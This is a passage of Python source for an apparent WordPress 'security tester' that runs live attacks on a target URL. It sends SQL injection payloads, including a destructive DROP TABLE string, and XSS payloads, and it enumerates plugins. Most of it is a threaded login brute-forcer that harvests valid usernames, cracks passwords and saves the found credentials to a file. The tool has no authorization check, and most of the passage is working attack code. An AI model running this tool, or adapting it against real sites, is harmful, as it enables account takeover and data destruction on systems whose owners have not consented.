                for param in params[:3]:  # Test first 3 parameters
                    if '=' in param:
                        param_name = param.split('=')[0]
                        test_url = f"{base_url}?{param_name}="
                        test_urls.append((test_url, param_name))
        
        # If no URLs found, use common WordPress parameters
        if not test_urls:
            test_urls = [
                (self.base_url + '/?s=', 'Search parameter'),
                (self.base_url + '/?cat=', 'Category parameter'),
                (self.base_url + '/?tag=', 'Tag parameter'),
                (self.base_url + '/?author=', 'Author parameter'),
                (self.base_url + '/?p=', 'Post ID parameter')
            ]
        
        # SQL injection payloads
        sql_payloads = [
            ("' OR '1'='1", "Basic SQLi"),
            ("' OR 1=1--", "Comment bypass"),
            ("' UNION SELECT null--", "UNION based"),
            ("' AND SLEEP(5)--", "Time-based"),
            ("'; DROP TABLE users--", "Destructive SQL")
        ]
        
        vulnerabilities_found = False
        
        for base_url, param_name in test_urls[:10]:  # Test first 10 URLs
            self.print_result("INFO", f"Testing parameter: {param_name}", base_url)
            
            for payload, payload_desc in sql_payloads:
                test_url = base_url + urllib.parse.quote(payload)
                response = self.send_request(test_url)
                
                if response:
                    # Check for SQL error messages
                    sql_errors = [
                        'SQL syntax',
                        'mysql_fetch',
                        'mysql_query',
                        'ORA-',
                        'PostgreSQL',
                        'syntax error',
                        'unclosed quotation',
                        'You have an error in your SQL'
                    ]
                    
                    for error in sql_errors:
                        if error.lower() in response.text.lower():
                            self.print_result("FAILED", f"SQL injection vulnerability found", 
                                            test_url, f"Parameter: {param_name}", f"Payload: {payload_desc}")
                            vulnerabilities_found = True
                            break
                
                time.sleep(0.1)  # Small delay
        
        if not vulnerabilities_found:
            self.print_result("SUCCESS", "No SQL injection vulnerabilities detected")

    def test_xss_vulnerabilities(self):
        """Test for Cross-Site Scripting vulnerabilities"""
        self.print_test_header("XSS Vulnerability Tests")
        
        # Find search and form submission URLs
        response = self.send_request(self.base_url)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # Look for search forms
        test_urls = []
        forms = soup.find_all('form')
        for form in forms[:5]:
            action = form.get('action', '')
            method = form.get('method', 'get').lower()
            
            if action:
                if action.startswith('/'):
                    action_url = self.base_url + action
                elif action.startswith('http'):
                    action_url = action
                else:
                    action_url = self.base_url + '/' + action
                
                # Look for input fields
                inputs = form.find_all('input')
                for inp in inputs[:3]:
                    name = inp.get('name', '')
                    if name and name.lower() in ['s', 'q', 'search', 'query']:
                        test_urls.append((action_url, name, method))
        
        # If no forms found, use default search URL
        if not test_urls:
            test_urls = [(self.base_url + '/', 's', 'get')]
        
        # XSS payloads
        xss_payloads = [
            ('<script>alert("XSS")</script>', 'Basic script'),
            ('"><script>alert("XSS")</script>', 'Attribute breakout'),
            ('javascript:alert("XSS")', 'JavaScript protocol'),
            ('<img src=x onerror=alert("XSS")>', 'Image error handler')
        ]
        
        vulnerabilities_found = False
        
        for url, param_name, method in test_urls:
            self.print_result("INFO", f"Testing for XSS in {param_name}", url)
            
            for payload, payload_desc in xss_payloads:
                if method == 'get':
                    test_url = f"{url}?{param_name}={urllib.parse.quote(payload)}"
                    response = self.send_request(test_url)
                else:
                    data = {param_name: payload}
                    response = self.send_request(url, method='POST', data=data)
                
                if response and payload in response.text:
                    self.print_result("FAILED", f"XSS vulnerability found", 
                                    url, f"Parameter: {param_name}", f"Payload: {payload_desc}")
                    vulnerabilities_found = True
                    break
                
                time.sleep(0.1)
        
        if not vulnerabilities_found:
            self.print_result("SUCCESS", "No XSS vulnerabilities detected")

    def detect_plugins_themes(self):
        """Detect installed plugins and themes"""
        self.print_test_header("Plugin & Theme Detection")
        
        # Common plugins to check
        common_plugins = [
            '/wp-content/plugins/contact-form-7/',
            '/wp-content/plugins/yoast-seo/',
            '/wp-content/plugins/akismet/',
            '/wp-content/plugins/wordfence/',
            '/wp-content/plugins/woocommerce/',
            '/wp-content/plugins/elementor/',
            '/wp-content/plugins/jetpack/'
        ]
        
        detected_plugins = []
        
        for plugin_path in common_plugins:
            plugin_url = self.base_url + plugin_path
            response = self.send_request(plugin_url)
            
            if response and (response.status_code == 200 or response.status_code == 403):
                plugin_name = plugin_path.split('/')[-2]
                detected_plugins.append(plugin_name)
                self.print_result("INFO", f"Plugin detected: {plugin_name}", plugin_url)
        
        # Detect from page source
        response = self.send_request(self.base_url)
        if response:
            # Look for plugin references
            plugin_patterns = [
                r'/wp-content/plugins/([^/]+)/',
                r'plugins/([^/]+)/',
                r'wp-content/plugins/([^/]+)\.(js|css)'
            ]
            
            for pattern in plugin_patterns:
                matches = re.findall(pattern, response.text)
                for match in matches:
                    if isinstance(match, tuple):
                        plugin_name = match[0]
                    else:
                        plugin_name = match
                    
                    if plugin_name and plugin_name not in detected_plugins and len(plugin_name) > 2:
                        detected_plugins.append(plugin_name)
        
        if detected_plugins:
            self.print_result("INFO", f"Detected {len(detected_plugins)} plugins", 
                            f"Plugins: {', '.join(detected_plugins[:10])}")
        else:
            self.print_result("INFO", "No plugins detected or detection limited")

    def test_ssl_https(self):
        """Test SSL/HTTPS configuration"""
        self.print_test_header("SSL/HTTPS Configuration Test")
        
        if self.base_url.startswith('https://'):
            self.print_result("SUCCESS", "Site uses HTTPS", self.base_url)
            
            # Check for mixed content
            response = self.send_request(self.base_url)
            if response and 'http://' in response.text:
                self.print_result("WARNING", "Mixed content detected", self.base_url, "HTTP resources on HTTPS page")
        else:
            self.print_result("WARNING", "Site not using HTTPS", self.base_url, "Consider enabling SSL/TLS")
            
            # Check if HTTPS version exists
            https_url = self.base_url.replace('http://', 'https://')
            https_response = self.send_request(https_url)
            if https_response and https_response.status_code == 200:
                self.print_result("INFO", "HTTPS version exists", https_url, "Consider redirecting HTTP to HTTPS")

    def load_wordlists(self, username_file=None, password_file=None):
        """Load username and password wordlists"""
        print(f"\n{Fore.YELLOW}[*] Loading wordlists...{Style.RESET_ALL}")
        
        # Try to load from files if provided
        if username_file and os.path.exists(username_file):
            try:
                with open(username_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.username_list = [line.strip() for line in f if line.strip()]
                print(f"{Fore.GREEN}[+] Loaded {len(self.username_list)} usernames from file{Style.RESET_ALL}")
            except:
                print(f"{Fore.YELLOW}[!] Using default usernames{Style.RESET_ALL}")
        
        if password_file and os.path.exists(password_file):
            try:
                with open(password_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.password_list = [line.strip() for line in f if line.strip()]
                print(f"{Fore.GREEN}[+] Loaded {len(self.password_list)} passwords from file{Style.RESET_ALL}")
            except:
                print(f"{Fore.YELLOW}[!] Using default passwords{Style.RESET_ALL}")
        
        # Show summary
        print(f"\n{Fore.CYAN}[+] Wordlists loaded:{Style.RESET_ALL}")
        print(f"  Usernames: {len(self.username_list)} entries")
        print(f"  Passwords: {len(self.password_list)} entries")
        
        if len(self.username_list) > 0:
            print(f"  Sample usernames: {', '.join(self.username_list[:5])}")
        
        if len(self.password_list) > 0:
            print(f"  Sample passwords: {', '.join(self.password_list[:5])}")

    def brute_force_login_single(self, username, password, login_url):
        """Attempt single login with username and password"""
        try:
            # Get login page first
            response = self.send_request(login_url)
            if not response:
                return False, "no_response"
            
            # Prepare login data
            login_data = {
                'log': username,
                'pwd': password,
                'wp-submit': 'Log In',
                'redirect_to': self.base_url + '/wp-admin/',
                'testcookie': '1'
            }
            
            # Send login request
            headers = {'Referer': login_url, 'Content-Type': 'application/x-www-form-urlencoded'}
            response = self.send_request(login_url, method='POST', data=login_data, headers=headers)
            
            if not response:
                return False, "no_login_response"
            
            # Check for successful login
            if 'wp-admin' in response.url or 'wordpress_logged_in' in str(response.headers.get('Set-Cookie', '')):
                return True, "login_success"
            elif 'The password you entered for the username' in response.text:
                return False, "username_exists_wrong_password"
            elif 'Invalid username' in response.text:
                return False, "invalid_username"
            elif 'too many' in response.text.lower():
                return False, "rate_limited"
            else:
                return False, "login_failed"
            
        except Exception as e:
            return False, f"exception: {str(e)[:50]}"

    def brute_force_login(self, mode="both", specific_username=None, specific_password=None):
        """Brute force WordPress login with different modes"""
        self.print_test_header("WordPress Login Brute Force")
        
        # Check login page
        if not self.test_wp_login_exists():
            self.print_result("FAILED", "Cannot proceed - login page not accessible")
            return []
        
        login_url = self.base_url + self.wp_paths['login']
        
        # Prepare test combinations
        test_combinations = []
        
        if mode == "both":
            print(f"{Fore.YELLOW}[*] Testing {len(self.username_list)} usernames × {len(self.password_list)} passwords{Style.RESET_ALL}")
            for username in self.username_list[:50]:  # Limit to first 50
                for password in self.password_list[:50]:  # Limit to first 50
                    test_combinations.append((username, password))
        
        elif mode == "username_only" and specific_password:
            print(f"{Fore.YELLOW}[*] Testing {len(self.username_list)} usernames with password: {specific_password}{Style.RESET_ALL}")
            for username in self.username_list:
                test_combinations.append((username, specific_password))
        
        elif mode == "password_only" and specific_username:
            print(f"{Fore.YELLOW}[*] Testing username: {specific_username} with {len(self.password_list)} passwords{Style.RESET_ALL}")
            for password in self.password_list:
                test_combinations.append((specific_username, password))
        
        elif mode == "single" and specific_username and specific_password:
            print(f"{Fore.YELLOW}[*] Testing single combination: {specific_username}:{specific_password}{Style.RESET_ALL}")
            test_combinations.append((specific_username, specific_password))
        
        else:
            self.print_result("FAILED", "Invalid mode or missing parameters")
            return []
        
        total_tests = len(test_combinations)
        if total_tests == 0:
            self.print_result("FAILED", "No test combinations")
            return []
        
        print(f"{Fore.CYAN}[*] Total combinations: {total_tests}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Using {self.max_workers} workers{Style.RESET_ALL}")
        
        found_credentials = []
        valid_usernames = []
        tested = 0
        start_time = time.time()
        
        # Progress display
        def show_progress():
            elapsed = time.time() - start_time
            progress = (tested / total_tests) * 100
            speed = tested / elapsed if elapsed > 0 else 0
            
            bar_length = 30
            filled = int(bar_length * tested // total_tests)
            bar = '█' * filled + '░' * (bar_length - filled)
            
            print(f"\r  {Fore.CYAN}[{bar}] {progress:6.2f}% | {tested}/{total_tests} | {speed:.1f} req/sec{Style.RESET_ALL}", 
                  end='', flush=True)
        
        print(f"\n{Fore.CYAN}[*] Starting attack...{Style.RESET_ALL}")
        show_progress()
        
        # Use threading for concurrent testing
        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            future_to_test = {}
            for username, password in test_combinations:
                future = executor.submit(self.brute_force_login_single, username, password, login_url)
                future_to_test[future] = (username, password)
            
            for future in as_completed(future_to_test):
                tested += 1
                username, password = future_to_test[future]
                
                try:
                    success, status = future.result(timeout=20)
                    
                    if success:
                        credential = f"{username}:{password}"
                        self.print_result("SUCCESS", f"VALID CREDENTIALS FOUND: {credential}", login_url)
                        found_credentials.append({
                            'username': username,
                            'password': password,
                            'url': login_url,
                            'timestamp': datetime.now().isoformat()
                        })
                        
                        # Save immediately
                        self.results["credentials_found"].append(credential)
                        
                        if self.stop_on_success:
                            executor.shutdown(wait=False)
                            for f in future_to_test:
                                f.cancel()
                            break
                    
                    elif status == "username_exists_wrong_password":
                        if username not in valid_usernames:
                            valid_usernames.append(username)
                            self.results["valid_usernames"].append(username)
                    
                    # Update progress every 10 tests
                    if tested % 10 == 0 or tested == total_tests:
                        show_progress()
                
                except Exception as e:
                    if tested % 10 == 0 or tested == total_tests:
                        show_progress()
        
        print()  # New line after progress
        
        # Summary
        elapsed_time = time.time() - start_time
        
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║{'BRUTE FORCE SUMMARY':^70}║")
        print(f"╠{'═' * 70}╣{Style.RESET_ALL}")
        
        if found_credentials:
            print(f"{Fore.GREEN}║ Found {len(found_credentials)} valid credentials!{' ' * 35} ║{Style.RESET_ALL}")
            for i, cred in enumerate(found_credentials[:3]):
                print(f"{Fore.GREEN}║ {i+1:2d}. {cred['username']:<20} : {cred['password']:<25} ║{Style.RESET_ALL}")
            
            # Save to file
            creds_file = os.path.join(self.output_dir, "found_credentials.txt")
            try:
                with open(creds_file, 'w', encoding='utf-8') as f:
                    for cred in found_credentials:
                        f.write(f"{cred['username']}:{cred['password']}\n")
                print(f"{Fore.GREEN}║ Credentials saved to: {creds_file}{' ' * 25} ║{Style.RESET_ALL}")
            except:
                pass
        
        if valid_usernames:
            print(f"{Fore.YELLOW}║ Found {len(valid_usernames)} valid usernames (wrong password){' ' * 23} ║{Style.RESET_ALL}")
            users_file = os.path.join(self.output_dir, "valid_usernames.txt")
            try:
                with open(users_file, 'w', encoding='utf-8') as f:
                    f.write('\n'.join(valid_usernames))
            except:
                pass
        
        print(f"{Fore.CYAN}╠{'═' * 70}╣{Style.RESET_ALL}")
        print(f"{Fore.WHITE}║ Tests: {tested}/{total_tests} | Time: {elapsed_time:.1f}s | Speed: {(tested/elapsed_time):.1f} req/sec{' ' * 8} ║{Style.RESET_ALL}")
        print(f"{Fore.CYAN}╚{'═' * 70}╝{Style.RESET_ALL}")
        
        return found_credentials

    def generate_report(self):
        """Generate comprehensive security report in TXT format"""
        self.print_test_header("Generating Security Report")
        
        # Calculate security score
        stats = self.results["statistics"]
        total = stats["total"]
        
        if total > 0:
            security_score = (stats["passed"] / total) * 100
            self.results["security_score"] = round(security_score, 2)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.txt")
        
        try:
            with open(report_file, 'w', encoding='utf-8') as f:
                # Header
                f.write("=" * 80 + "\n")
                f.write("WORDPRESS SECURITY ASSESSMENT REPORT\n")
                f.write("=" * 80 + "\n\n")
                
                # Creator info
                f.write(f"Created by: {self.creator}\n")
                f.write(f"Telegram: {self.telegram}\n")
                f.write(f"Report generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
                
                # Target info
                f.write("TARGET INFORMATION\n")
                f.write("-" * 40 + "\n")
                f.write(f"URL: {self.base_url}\n")
                f.write(f"Scan date: {self.results['scan_date']}\n")
                f.write(f"User Agent: {self.user_agent[:50]}...\n\n")
                
                # Statistics
                f.write("TEST STATISTICS\n")
                f.write("-" * 40 + "\n")
                f.write(f"Total tests: {stats['total']}\n")
                f.write(f"Passed: {stats['passed']}\n")
                f.write(f"Failed: {stats['failed']}\n")
                f.write(f"Warnings: {stats['warnings']}\n")
                f.write(f"Security Score: {self.results['security_score']:.1f}%\n\n")
                
                # Critical findings
                if self.results["critical_findings"]:
                    f.write("CRITICAL FINDINGS\n")
                    f.write("-" * 40 + "\n")
                    for finding in self.results["critical_findings"][:20]:
                        f.write(f"• {finding}\n")
                    f.write("\n")
                
                # Credentials found
                if self.results["credentials_found"]:
                    f.write("VALID CREDENTIALS FOUND\n")
                    f.write("-" * 40 + "\n")
                    for cred in self.results["credentials_found"][:10]:
                        f.write(f"• {cred}\n")
                    f.write("\n")
                
                # Valid usernames
                if self.results["valid_usernames"]:
                    f.write("VALID USERNAMES (wrong password)\n")
                    f.write("-" * 40 + "\n")
                    for user in self.results["valid_usernames"][:20]:
                        f.write(f"• {user}\n")
                    f.write("\n")
                
                # Detailed test results
                f.write("DETAILED TEST RESULTS\n")
                f.write("=" * 80 + "\n\n")
                
                for test_category, test_results in self.results["tests"].items():
                    if test_results:
                        f.write(f"\n{test_category.upper()}\n")
                        f.write("-" * 40 + "\n")
                        
                        for result in test_results[:10]:
                            status = result["status"]
                            message = result["message"]
                            details = result.get("details", "")
                            payload = result.get("payload", "")
                            
                            f.write(f"[{status}] {message}\n")
                            if details:
                                f.write(f"    Details: {details}\n")
                            if payload:
                                f.write(f"    Payload: {payload}\n")
                        f.write("\n")
                
                # Recommendations
                f.write("SECURITY RECOMMENDATIONS\n")
                f.write("=" * 80 + "\n\n")
                
                recommendations = []
                
                if self.results["credentials_found"]:
                    recommendations.append("CHANGE ALL PASSWORDS IMMEDIATELY, especially admin accounts")
                
                if any("FAILED" in str(f) for f in self.results["critical_findings"]):
                    recommendations.append("Address critical vulnerabilities immediately")
                
                if not self.base_url.startswith('https://'):
                    recommendations.append("Implement HTTPS and redirect all HTTP traffic")
                
                if not recommendations:
                    recommendations = [
                        "Keep WordPress core, plugins, and themes updated",
                        "Use strong, unique passwords for all accounts",
                        "Enable two-factor authentication",
                        "Install a security plugin like Wordfence",
                        "Regularly backup your WordPress site",
                        "Limit login attempts and implement CAPTCHA",
                        "Remove unused plugins and themes",
                        "Implement proper file permissions",
                        "Use a Web Application Firewall (WAF)",
                        "Regularly audit and monitor your site"
                    ]
                
                for i, rec in enumerate(recommendations, 1):
                    f.write(f"{i:2d}. {rec}\n")
                
                # Footer
                f.write("\n" + "=" * 80 + "\n")
                f.write("END OF REPORT\n")
                f.write("=" * 80 + "\n")
                f.write(f"\nReport generated by WordPress Security Tester v4.0\n")
                f.write(f"Created by: {self.creator} | Telegram: {self.telegram}\n")
            
            self.print_result("SUCCESS", f"Report saved to: {report_file}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating report: {str(e)[:50]}")

    def run_full_scan(self):
        """Run complete security scan"""
        self.print_banner()
        
        print(f"{Fore.CYAN}[*] Starting comprehensive WordPress security scan...{Style.RESET_ALL}\n")
        
        # Run all security tests
        tests = [
            ("WordPress Detection", self.detect_wordpress),
            ("Login Page Check", self.test_wp_login_exists),
            ("Admin Panel Check", self.test_wp_admin_panel),
            ("Security Headers", self.check_security_headers),
            ("XML-RPC Tests", self.test_xmlrpc),
            ("REST API Tests", self.test_rest_api),
            ("Directory Listing", self.test_directory_listing),
            ("Common Vulnerabilities", self.test_common_vulnerabilities),
            ("File Upload Tests", self.test_file_upload_vulnerability),
            ("SQL Injection Tests", self.test_sql_injection),
            ("XSS Tests", self.test_xss_vulnerabilities),
            ("Plugin Detection", self.detect_plugins_themes),
            ("SSL/HTTPS Tests", self.test_ssl_https)
        ]
        
        for test_name, test_func in tests:
            try:
                test_func()
                time.sleep(0.3)
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")
        
        # Generate report
        self.generate_report()
        
        print(f"\n{Fore.GREEN}[+] Full security scan completed!{Style.RESET_ALL}")

    def interactive_menu(self):
        """Interactive menu for the security tester"""
        while True:
            print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
            print(f"║{'WORDPRESS SECURITY TESTER v4.0':^70}║")
            print(f"║{'Created by: @silent_mimi':^70}║")
            print(f"╠{'═' * 70}╣")
            print(f"║ {Fore.WHITE}1.{Fore.CYAN} Run Full Security Scan{' ' * 45} ║")
            print(f"║ {Fore.WHITE}2.{Fore.CYAN} Brute Force Login Attack{' ' * 43} ║")
            print(f"║ {Fore.WHITE}3.{Fore.CYAN} Check Security Headers{' ' * 45} ║")
            print(f"║ {Fore.WHITE}4.{Fore.CYAN} Test Admin Panel{' ' * 50} ║")
            print(f"║ {Fore.WHITE}5.{Fore.CYAN} Load Custom Wordlists{' ' * 47} ║")
            print(f"║ {Fore.WHITE}6.{Fore.CYAN} Test XML-RPC Interface{' ' * 45} ║")
            print(f"║ {Fore.WHITE}7.{Fore.CYAN} Test REST API Security{' ' * 45} ║")
            print(f"║ {Fore.WHITE}8.{Fore.CYAN} Test SQL Injection{' ' * 48} ║")
            print(f"║ {Fore.WHITE}9.{Fore.CYAN} Test XSS Vulnerabilities{' ' * 43} ║")
            print(f"║ {Fore.WHITE}10.{Fore.CYAN} Detect Plugins & Themes{' ' * 44} ║")
            print(f"║ {Fore.WHITE}11.{Fore.CYAN} Generate Report{' ' * 51} ║")
            print(f"║ {Fore.WHITE}12.{Fore.CYAN} Configure Settings{' ' * 49} ║")
            print(f"║ {Fore.WHITE}0.{Fore.CYAN} Exit{' ' * 60} ║")
            print(f"╚{'═' * 70}╝{Style.RESET_ALL}")
            
            try:
                choice = input(f"\n{Fore.WHITE}Select option (0-12): {Style.RESET_ALL}").strip()
                
                if choice == '1':
                    self.run_full_scan()
                elif choice == '2':
                    self.brute_force_menu()
                elif choice == '3':
                    self.check_security_headers()
                elif choice == '4':
                    self.test_wp_admin_panel()
                elif choice == '5':
                    self.load_custom_wordlists()
                elif choice == '6':
                    self.test_xmlrpc()
                elif choice == '7':
                    self.test_rest_api()
                elif choice == '8':
                    self.test_sql_injection()
                elif choice == '9':
                    self.test_xss_vulnerabilities()
                elif choice == '10':
                    self.detect_plugins_themes()
                elif choice == '11':
                    self.generate_report()
                elif choice == '12':
                    self.configure_settings()
                elif choice == '0':
                    print(f"\n{Fore.GREEN}[+] Exiting... Goodbye!{Style.RESET_ALL}")
                    break
                else:
                    print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")

    def brute_force_menu(self):
        """Interactive brute force menu"""
        while True:
            print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
            print(f"║{'BRUTE FORCE ATTACK MENU':^70}║")
            print(f"╠{'═' * 70}╣")
            print(f"║ {Fore.WHITE}1.{Fore.CYAN} Test with default wordlists{' ' * 40} ║")
            print(f"║ {Fore.WHITE}2.{Fore.CYAN} Test specific username with password list{' ' * 26} ║")
            print(f"║ {Fore.WHITE}3.{Fore.CYAN} Test specific password with username list{' ' * 26} ║")
            print(f"║ {Fore.WHITE}4.{Fore.CYAN} Test single username/password{' ' * 37} ║")
            print(f"║ {Fore.WHITE}5.{Fore.CYAN} Configure attack parameters{' ' * 43} ║")
            print(f"║ {Fore.WHITE}6.{Fore.CYAN} Back to main menu{' ' * 50} ║")
            print(f"╚{'═' * 70}╝{Style.RESET_ALL}")
            
            try:
                choice = input(f"\n{Fore.WHITE}Select option (1-6): {Style.RESET_ALL}").strip()
                
                if choice == '1':
                    print(f"{Fore.YELLOW}[!] This will test {len(self.username_list)} usernames × {len(self.password_list)} passwords{Style.RESET_ALL}")
                    confirm = input(f"{Fore.WHITE}Continue? (y/n): {Style.RESET_ALL}").strip().lower()
                    if confirm in ['y', 'yes']:
                        self.brute_force_login(mode="both")
                
                elif choice == '2':
                    username = input(f"{Fore.WHITE}Enter username to test: {Style.RESET_ALL}").strip()
                    if username:
                        self.brute_force_login(mode="password_only", specific_username=username)
                    else:
                        print(f"{Fore.RED}[!] Username is required{Style.RESET_ALL}")
                
                elif choice == '3':
                    password = input(f"{Fore.WHITE}Enter password to test: {Style.RESET_ALL}").strip()
                    if password:
                        self.brute_force_login(mode="username_only", specific_password=password)
                    else:
                        print(f"{Fore.RED}[!] Password is required{Style.RESET_ALL}")
                
                elif choice == '4':
                    username = input(f"{Fore.WHITE}Enter username: {Style.RESET_ALL}").strip()
                    password = input(f"{Fore.WHITE}Enter password: {Style.RESET_ALL}").strip()
                    if username and password:
                        self.brute_force_login(mode="single", specific_username=username, specific_password=password)
                    else:
                        print(f"{Fore.RED}[!] Both username and password are required{Style.RESET_ALL}")
                
                elif choice == '5':
                    self.configure_brute_force()
                
                elif choice == '6':
                    break
                
                else:
                    print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
            
            except KeyboardInterrupt:
                print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")

    def configure_brute_force(self):
        """Configure brute force parameters"""
        print(f"\n{Fore.CYAN}[*] Configure Brute Force Parameters{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Configuration:{Style.RESET_ALL}")
        print(f"  Max Workers: {self.max_workers}")
        print(f"  Delay: {self.delay}s")
        print(f"  Max Attempts: {self.max_attempts or 'Unlimited'}")
        print(f"  Stop on Success: {self.stop_on_success}")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"  1. Change max workers (1-50)")
        print(f"  2. Change delay (0-5 seconds)")
        print(f"  3. Change max attempts")
        print(f"  4. Toggle stop on success")
        print(f"  5. Back to brute force menu")
        
        try:
            choice = input(f"\n{Fore.WHITE}Select option (1-5): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                workers = input("Enter number of workers (1-50): ").strip()
                if workers.isdigit():
                    workers = int(workers)
                    if 1 <= workers <= 50:
                        self.max_workers = workers
                        print(f"{Fore.GREEN}[+] Workers set to: {workers}{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 1 and 50{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            
            elif choice == '2':
                delay = input("Enter delay in seconds (0-5): ").strip()
                try:
                    delay = float(delay)
                    if 0 <= delay <= 5:
                        self.delay = delay
                        print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 0 and 5 seconds{Style.RESET_ALL}")
                except:
                    print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
            
            elif choice == '3':
                attempts = input("Enter maximum attempts (0 for unlimited): ").strip()
                if attempts.isdigit():
                    attempts = int(attempts)
                    if attempts >= 0:
                        self.max_attempts = attempts if attempts > 0 else None
                        status = attempts if attempts > 0 else 'Unlimited'
                        print(f"{Fore.GREEN}[+] Max attempts set to: {status}{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be 0 or positive{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            
            elif choice == '4':
                self.stop_on_success = not self.stop_on_success
                status = "Yes" if self.stop_on_success else "No"
                print(f"{Fore.GREEN}[+] Stop on first success: {status}{Style.RESET_ALL}")
            
            elif choice == '5':
                return
            
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
        
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Configuration cancelled{Style.RESET_ALL}")

    def load_custom_wordlists(self):
        """Load custom wordlists"""
        print(f"\n{Fore.CYAN}[*] Load Custom Wordlists{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current directory files:{Style.RESET_ALL}")
        txt_files = [f for f in os.listdir('.') if f.endswith('.txt')]
        for i, file in enumerate(txt_files[:10]):
            print(f"  {i+1}. {file}")
        if len(txt_files) > 10:
            print(f"  ... and {len(txt_files) - 10} more files")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"  1. Enter file paths manually")
        print(f"  2. Use default wordlists")
        print(f"  3. Cancel")
        
        try:
            choice = input(f"\n{Fore.WHITE}Select option (1-3): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                username_file = input(f"{Fore.WHITE}Enter username list file path: {Style.RESET_ALL}").strip()
                password_file = input(f"{Fore.WHITE}Enter password list file path: {Style.RESET_ALL}").strip()
                
                self.load_wordlists(username_file if username_file else None, 
                                  password_file if password_file else None)
            
            elif choice == '2':
                print(f"{Fore.GREEN}[+] Loading default wordlists...{Style.RESET_ALL}")
                self.load_wordlists()
            
            elif choice == '3':
                return
            
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
        
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Operation cancelled{Style.RESET_ALL}")

    def configure_settings(self):
        """Configure tool settings"""
        print(f"\n{Fore.CYAN}[*] Configure Settings{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
        print(f"  1. Timeout: {self.timeout}s")
        print(f"  2. User Agent: {self.user_agent[:50]}...")
        print(f"  3. Delay: {self.delay}s")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"  1. Change timeout")
        print(f"  2. Change user agent")
        print(f"  3. Change delay")
        print(f"  4. Back to main menu")
        
        try:
            choice = input(f"\n{Fore.WHITE}Select option (1-4): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                timeout = input("Enter timeout in seconds (1-60): ").strip()
                if timeout.isdigit():
                    timeout = int(timeout)
                    if 1 <= timeout <= 60:
                        self.timeout = timeout
                        print(f"{Fore.GREEN}[+] Timeout set to: {timeout}s{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 1 and 60 seconds{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            
            elif choice == '2':
                user_agent = input("Enter custom user agent (or Enter for default): ").strip()
                if user_agent:
                    self.user_agent = user_agent
                    self.session.headers.update({'User-Agent': user_agent})
                    print(f"{Fore.GREEN}[+] User agent updated{Style.RESET_ALL}")
                else:
                    default_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                    self.user_agent = default_ua
                    self.session.headers.update({'User-Agent': default_ua})
                    print(f"{Fore.GREEN}[+] Reset to default user agent{Style.RESET_ALL}")
            
            elif choice == '3':
                delay = input("Enter delay in seconds (0-5): ").strip()
                try:
                    delay = float(delay)
                    if 0 <= delay <= 5:
                        self.delay = delay
                        print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Must be between 0 and 5 seconds{Style.RESET_ALL}")
                except:
                    print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
            
            elif choice == '4':
                return
            
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")
        
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Configuration cancelled{Style.RESET_ALL}")

def main():
    """Main function"""
    # Banner
    print(f"{Fore.CYAN}")
    print("╔══════════════════════════════════════════════════════════════════════════════╗")
    print("║              WORDPRESS SECURITY TESTER v4.0                                 ║")
    print("║               Advanced Security Assessment Tool                             ║")
    print("║                    Created by: @silent_mimi                                 ║")
    print("║                    Telegram: @silent_mimi                                   ║")
    print("╚══════════════════════════════════════════════════════════════════════════════╝")
    print(Style.RESET_ALL)
    
    # Get target URL
    while True:
        target_url = input(f"\n{Fore.WHITE}Enter WordPress site URL (e.g., https://example.com): {Style.RESET_ALL}").strip()
        
        if not target_url:
            print(f"{Fore.RED}[!] URL is required{Style.RESET_ALL}")
            continue
        
        # Add protocol if missing
